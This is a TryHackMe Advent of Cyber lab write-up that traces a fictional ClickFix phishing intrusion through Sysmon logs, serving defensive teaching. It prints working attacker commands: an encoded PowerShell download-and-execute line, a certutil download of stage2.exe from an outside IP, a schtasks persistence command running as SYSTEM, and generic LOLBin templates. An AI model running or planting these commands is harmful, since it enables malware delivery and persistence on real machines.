# [Homemade](https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7rx4o6) - TryHackMe

**Platform:** ![TryHackMe](https://img.shields.io/badge/TryHackMe-1abc9c?style=flat-square) | **Event:** Advent of Cyber 2026 | **Topic:** Living Off the Land (LOTL), LOLBins, ClickFix, Sysmon log analysis

## Scenario

I play McSkidy again, working alone from the SOC hall on generator power. An EDR alert has just fired for unusual outbound network activity from `WAREVILLE-DSKTP-007`, a workstation that belongs to Marge Reeves, a control-room technician. No antivirus alert came before it.

My job is to walk backward through the logs, stage by stage, and rebuild exactly what the GET Bandits did to this machine before the blackout.

## Learning Objectives

- Understand what Living Off the Land (LOTL) is and why attackers abuse trusted Windows tools (LOLBins) instead of custom malware
- Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity
- Analyze Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence


## Task 1: Introduction

I clicked on Start Machine and waited for it to boot. The lab opened the Windows host in a split-view.

## Task 2: Living Off the Land

### What is Living Off the Land?

McSkidy pulled a full week of antivirus alerts from the Wareville Power Grid fleet, right up to the moment the lights went out, and found nothing related to the intrusion. The reason is that the GET Bandits never dropped custom malware on disk. Every tool they used was already on the machine, signed by Microsoft, and used by IT teams every day.

That is **Living Off the Land (LOTL)**: using legitimate, pre-installed, trusted operating system processes to run malicious code, move around a network or steal data, instead of bringing in custom malware. These trusted processes are called **LOLBins** (Living Off the Land Binaries).

It works so well against defences for a few reasons:

- The process is digitally signed by Microsoft or another trusted vendor, which can make a defender assume the execution is legitimate.
- Traditional antivirus is signature based. It looks for known-bad files, and a known-good tool being misused does not match anything.
- The activity blends into normal admin noise, since PowerShell, CMD, Scheduled Tasks, certutil and rundll32 are what sysadmins use every day.
- It leaves very little forensic residue. There is no new executable to reverse engineer, especially with fileless or memory-only attacks.

This does not make LOTL undetectable. It means detection has to move from asking "is this file bad?" to asking "is this normal tool being used in an abnormal way?".

The room points to the [LOLBAS project](https://lolbas-project.github.io/), which catalogs Windows binaries with documented abuse potential. Its Unix/Linux counterpart is [GTFOBins](https://gtfobins.org/). The point is not to memorize either one but to learn to recognize the pattern of abuse.

### Answers

**What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?**

`LOLBAS`

## Task 3: From Phishing to LOTL Execution

### The phishing page (ClickFix)

It starts with a phishing email, as most intrusions do, and this one was personal. Marge got the same town-wide "Winter Paid Leave Program" email as everyone else, but hers had a link to "confirm" the details. The link led to a Wareville Paid Leave Claim Portal page that asked her to verify she was human before showing her payout confirmation.

The page shows what looks like an ordinary CAPTCHA with a checkbox reading "Verify you are human". Clicking it solves nothing. It runs JavaScript that silently copies a PowerShell command to her clipboard and then swaps the page for "Additional verification required" instructions telling her to press `Win + R`, paste with `Ctrl + V` and press Enter.

<img width="1550" height="784" alt="image" src="https://github.com/user-attachments/assets/3e97bbca-44c3-48f4-a150-a7a3a598b7c1" />

This technique is called **ClickFix**, a fake CAPTCHA with a "paste and run" social engineering trick. There is no exploit and no malicious attachment for a mail gateway or antivirus to flag. Marge runs the attacker's command herself, in her own user context, through the Run dialog. To make things worse, she uses the Administrator account for her daily work, so the payload ran with those rights.

<img width="818" height="452" alt="image" src="https://github.com/user-attachments/assets/3aa7d835-021c-4de1-a4c7-213627f61a35" />

### Testing the fake page myself

The lab machine has a replica of the attacker's website, a shortcut called `Wareville Rewards` on the Desktop. I opened it and got the human verification page. When I clicked Verify, my browser showed an alert. uBlock Origin blocked a potential ClickFix attack and printed the command the page tried to put on my clipboard:

```
powershell.exe -nop -w hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==
```

<img width="1702" height="67" alt="image" src="https://github.com/user-attachments/assets/9a370c26-305d-4f17-87a8-9fad9c3d2c58" />


### A quick note on Sysmon

**Sysmon (System Monitor)** is a free Microsoft Sysinternals tool that records detailed system activity to the Windows Event Log. The standard Windows logs miss a lot of forensic context, such as the full command line a process was started with, and Sysmon fills in those gaps with more than 25 event types. Every event carries a UTC timestamp and a unique process GUID, which is what lets me match events that belong to the same process. I read them in Event Viewer under `Applications and Services Logs/Microsoft/Windows/Sysmon/Operational`.

The event types fall into a few groups:

| Group | What it records | Event IDs |
|---|---|---|
| Processes and code | Process creation with full command line, parent process and file hashes | **1** |
| | Process termination, loaded drivers and DLLs, remote threads | 5, 6, 7, 8 |
| | Suspicious process access, such as credential dumping against LSASS | 10 |
| Network and DNS | TCP/UDP connections linked to the process that made them | **3** |
| | DNS queries | 22 |
| Files and registry | File creation and deletion | **11** |
| | Changed file creation timestamps, used to cover tracks | 2 |
| | Registry changes | 13 |
| Sysmon itself | Sysmon service starting and stopping | 4 |

The three in bold are the ones I use in this room. In real environments, teams ship these logs into a SIEM, Windows Event Collection or an EDR platform, then use them for threat hunting and to rebuild attack timelines, which is what I am doing by hand here.

### Investigating the execution

On the Windows host I opened the event log file `task3-logs.evtx` from the Desktop. The room's own steps are to open the right log file, make sure it is the one open in Event Viewer, use the Event ID column to tell the events apart and then read the log data. The file holds two Sysmon events: Event ID 1 (process creation) and Event ID 3 (a network connection made by that same process).


I started with Event ID 1. It shows `powershell.exe` running with an encoded command I cannot read at a glance.


The room explains the red flags in the command line:

<img width="1568" height="756" alt="image" src="https://github.com/user-attachments/assets/753b70cd-7be4-460b-97a4-e461805e66bc" />


Further down the same event, the parent is `C:\Windows\explorer.exe`, running as `WAREVILLE-DSKTP\Administrator` with a High integrity level.


Explorer is the process behind the desktop and the Run dialog, so Explorer starting PowerShell is not suspicious on its own. Shortcuts and the Run box do it all the time, and that is why the CommandLine is what needs checking. There is also no email attachment or Office program anywhere in the logs. The victim pasted the command in herself.

### Decoding the command

I decoded the Base64 string in CyberChef. My first attempt used only the `From Base64` operation and the output came out as garbled text with `NUL` characters between every letter. That happens because PowerShell encodes the command as UTF-16LE. The room's recipe is `From Base64` followed by `Decode text` with the UTF-16LE (1200) encoding, and that gives the readable command:

<img width="1568" height="564" alt="image" src="https://github.com/user-attachments/assets/fcd5bc35-39aa-4103-949f-bac4bceb109f" />

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

The URL is defanged here. In plain terms, the code reaches out to the internet, grabs a script and runs it straight away. It hands that script to `Invoke-Expression` (`IEX` for short), which executes it directly from the computer's memory.

### Confirming the connection

Next I opened Event ID 3, the network connection:

```
Network connection detected:
UtcTime: 2026-07-23 12:24:33.938
ProcessId: 5624
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
User: WAREVILLE-DSKTP\Administrator
Protocol: tcp
Initiated: true
SourceIp: 10.82.79.212
SourceHostname: WAREVILLE-DSKTP-007.eu-west-1.compute.internal
DestinationIp: 179.197.236.7
DestinationHostname: srv1849555.hstgr.cloud
DestinationPort: 80
```

<img width="1568" height="630" alt="image" src="https://github.com/user-attachments/assets/c64357d2-520b-42e1-abb2-6fe9e3691372" />

The `ProcessId` (5624) is the same as in the process creation event, which confirms that the encoded PowerShell execution is what made the connection. It went out to the GET Bandits server at `179.197.236.7` (`srv1849555.hstgr.cloud`) on port 80.

Because the downloaded code is never saved as a file on the hard drive, a normal antivirus that checks files has nothing to catch.

### Signals worth remembering

| Signal | Why it matters |
|---|---|
| `explorer.exe` spawning `powershell.exe` | A common, legitimate-looking relationship, but here it means a copy-pasted command in the Win + R window |
| `-EncodedCommand` / `-enc` / `-ec` | Hides the command from log review and simple string-matching detections |
| `-w hidden`, `-nop` | The attacker keeps the window hidden and silent so the user sees nothing |
| `IEX (...).DownloadString(...)` | Fileless download and execute, the code never lands on disk |

### Answers

**Which process is the parent of powershell.exe in the Sysmon log?**

`explorer.exe`

**After decoding the Base64 command, what URL does the script attempt to download from?**

`http://179.197.236.7/update.ps1`

**Which PowerShell command did the attacker use to run the downloaded script directly in memory?**

`IEX`

## Task 4: Downloading the Malicious Executable

### Downloading files with LOLBins

The only job of `update.ps1` is to fetch the real second stage of the attack, and it does that with another LOLBin, `certutil.exe`. This is a normal Windows tool for working with certificates, but it can also download files through its `-urlcache` parameter. Attackers like this because the tool is already on the system and looks harmless, so it rarely raises alarms.

`certutil.exe` is only one way to do this. Other legitimate Windows tools can download files too:

- `bitsadmin.exe` manages background file transfers (like Windows updates) and can be told to download a file from a web address.
- `curl.exe` is a legitimate download tool built into Windows.
- `mshta.exe` is designed to run HTML application files, but it can fetch and execute content straight from a URL.

### Investigating the download

I opened `task4-logs.evtx` from the Desktop. It holds three Sysmon events: process creation (Event ID 1), the network connection made by that process (Event ID 3) and the file written to the host (Event ID 11).


**Event ID 1 (process creation).** The command line is:

```
"C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
```

<img width="1568" height="756" alt="image" src="https://github.com/user-attachments/assets/e6a7b568-899e-4728-b319-076212b0d522" />

`certutil.exe -urlcache -split -f` is a well-known trick. A tool meant for certificates is being used to download a file over HTTP(S). A certificate tool reaching out to an unfamiliar outside IP address, instead of a normal company or Microsoft server, is the clue that turns certutil usage into suspicious activity. The parent is the same encoded PowerShell command from the fake CAPTCHA page (`ParentProcessId` 5624), so the chain is already visible: ClickFix, PowerShell, certutil.

**Event ID 3 (network connection).** A moment later the same process, `certutil.exe` (ProcessId 5764) running as `Administrator`, connected to `179.197.236.7` (`srv1849555.hstgr.cloud`) on port 80. The matching ProcessId confirms this connection belongs to the certutil execution I just looked at.

<img width="1568" height="685" alt="image" src="https://github.com/user-attachments/assets/ca5be069-e9a5-46ec-90ba-a683dd43bc0d" />

**Event ID 11 (file created).** Finally, a file was created that matches the target file on the attacker's web server, which means the download worked:

```
Image: C:\Windows\system32\certutil.exe
TargetFilename: C:\Windows\stage2.exe
```

<img width="1568" height="365" alt="image" src="https://github.com/user-attachments/assets/7aac51d0-f37e-4b24-bc3f-b65ea5f5f4a3" />

The target folder was chosen on purpose. `C:\Windows\` is where many real system files live, so `stage2.exe` looks like a legitimate Windows program there.

The room stresses that `certutil.exe` is genuinely used by sysadmins. If you only look at the process name you will never suspect an attack. You need the combination of parent process, arguments and destination address to make the call.

### Answers

**What certutil flag combination is being abused here to download a file instead of caching a certificate?**

`-urlcache -split -f`

**Where is the file written to disk as a result of the command?**

`C:\Windows\stage2.exe`

## Task 5: Keeping Access

### Persistence with a scheduled task

With `stage2.exe` sitting in `C:\Windows\`, the GET Bandits need it to survive a reboot or a cleanup attempt. This is called **persistence**, and they get it by registering a scheduled task, another everyday admin tool, disguised to blend in.

A scheduled task is a job that Windows runs automatically at a set time or event, such as at startup or when a user logs in. Windows and businesses use them constantly for harmless things like nightly backups. An attacker can create their own task to quietly relaunch their malware, so even after a reboot or a kill, it simply starts again.

### Investigating the malicious task

I opened `task5-logs.evtx` from the Desktop. It holds Sysmon process execution events, so I used the Filter Current Log option to show only Event ID 1. That still left 291 events. Event Viewer has no option to filter on a field like ParentProcessId, so I went through the events one by one and looked for the one whose parent process ID matched the earlier PowerShell process (5624). In hindsight, the Find option in the Actions pane with a search term like `schtasks` would probably have been quicker.

The event I was looking for is `schtasks.exe`:

```
"C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
```

<img width="1568" height="756" alt="image" src="https://github.com/user-attachments/assets/52f07968-b0a2-4c83-929b-0e79b63c84bd" />

The room walks through the red flags in this command:

- `/tn "WindowsUpdateCheck"` is the task name. It is chosen to look boring and official so that it blends in with the many real Windows Update tasks already on the system.
- `/sc onlogon` makes the task run every time a user logs on.
- `/ru "SYSTEM"` runs the task as SYSTEM, the most powerful account on Windows.
- `/tr` (task run) points to the exact `stage2.exe` file that certutil downloaded in the previous task.

The parent is again the encoded PowerShell command copied from the fake CAPTCHA page, which ties this stage to the same execution as the first two.

<img width="600" height="469" alt="image" src="https://github.com/user-attachments/assets/29512467-c54e-4483-967d-ad5fae5ea857" />


### Answers

**What native Windows utility is used to establish persistence in this stage?**

`schtasks.exe`

**What user context does the scheduled task run as?**

`SYSTEM`

## Wrapping Up

McSkidy now has the full picture of how the GET Bandits got a foothold at Wareville Power Grid without tripping a single antivirus alert or using any shady tools of their own. Every stage used a legitimate Windows utility:

| Stage | What happened | LOLBin used | Sysmon evidence |
|---|---|---|---|
| 1. Phishing | Fake CAPTCHA page (ClickFix) got Marge to paste a command into Win + R | Run dialog (`explorer.exe`) | Event ID 1, parent `explorer.exe` |
| 2. Execution | Hidden, encoded PowerShell downloaded `update.ps1` and ran it in memory | `powershell.exe` with `IEX` | Event IDs 1 and 3, PID 5624 |
| 3. Download | `stage2.exe` pulled from the attacker's server into `C:\Windows\` | `certutil.exe` | Event IDs 1, 3 and 11, PID 5764 |
| 4. Persistence | Scheduled task `WindowsUpdateCheck` set to run `stage2.exe` as SYSTEM at logon | `schtasks.exe` | Event ID 1, parent PowerShell |

### To explain simply

An attacker got into Marge's computer without using any hacking tools of their own. They used programs that were already on her Windows machine, and that's why antivirus never flagged anything.

It went in four steps:

1. **The trick:** Marge got an email with a link to a fake "verify you are human" page. The page secretly copied a command to her clipboard and told her to press Win + R, paste, and hit Enter. She did, so she ran the attacker's command herself, and she was logged in as Administrator, so it had full power.

2. **PowerShell:** The command ran PowerShell hidden, with the text scrambled in Base64 so nobody could read it at a glance. Once decoded, it said: go to the attacker's server and run the script you find there, straight from memory. Nothing was saved to disk, so there was no file for antivirus to catch.

3. **certutil:** That script then used certutil, a Windows tool meant for certificates, to download a malicious program called `stage2.exe` and save it in `C:\Windows\`, where it looks like a normal system file.

4. **schtasks:** To make sure the malware kept coming back after a restart, the attacker created a scheduled task named `WindowsUpdateCheck`, which sounds harmless. It runs `stage2.exe` every time someone logs in, with the highest privileges (SYSTEM).

The room's main lesson is that PowerShell, certutil and schtasks are all normal, trusted tools, so you can't judge them by name alone. You have to look at how they're being used: who started them, what arguments they were given, and where they connected. That's what you I did here with the Sysmon logs, tracing the chain from the fake page to the persistence step.

## Tools and commands

| Goal | Command or tool |
|---|---|
| Read the Sysmon logs | Event Viewer, saved `.evtx` files |
| Decode an encoded PowerShell command | CyberChef: `From Base64`, then `Decode text` (UTF-16LE 1200) |
| Download a file with a LOLBin | `certutil.exe -urlcache -split -f <url> <path>` (also `bitsadmin.exe`, `curl.exe`, `mshta.exe`) |
| Create a scheduled task | `schtasks.exe /create /sc onlogon /tn <name> /tr <path> /ru SYSTEM /f` |
| Look up documented LOLBin abuse | LOLBAS project (Windows), GTFOBins (Linux) |

## Key Takeaways

- Living Off the Land means attackers use tools that are already on the machine and signed by Microsoft, so there is no custom malware for antivirus to flag.
- Detection has to ask whether a normal tool is being used in an abnormal way, and not whether the file itself is bad.
- ClickFix needs no exploit or attachment. The victim runs the command themselves, which is why it slips past mail gateways and antivirus.
- Parent process, command line arguments and destination address are the combination that tells a legitimate use from an attack. Any one of them alone is not enough.
- `-w hidden`, `-nop` and `-enc` together are a strong red flag on a PowerShell command line.
- `IEX` with `DownloadString` runs code straight from memory, so nothing is written to disk.
- Matching the ProcessId across events is how I tied the process creation, network connection and file creation together.
- A task name like `WindowsUpdateCheck` is chosen to blend in, so the arguments (`/ru SYSTEM`, `/tr` pointing at a file in `C:\Windows\`) matter more than the name.
- Marge doing her daily work as Administrator made every stage run with high privileges. This point is my own observation and not the room's emphasis.
- The room suggests two follow-ups: Metasploit: The Basics for the red team view, where attackers bring their own toolkit, and Pyramid of Pain for the blue team view on why detecting behaviour beats blocking hashes or tools.
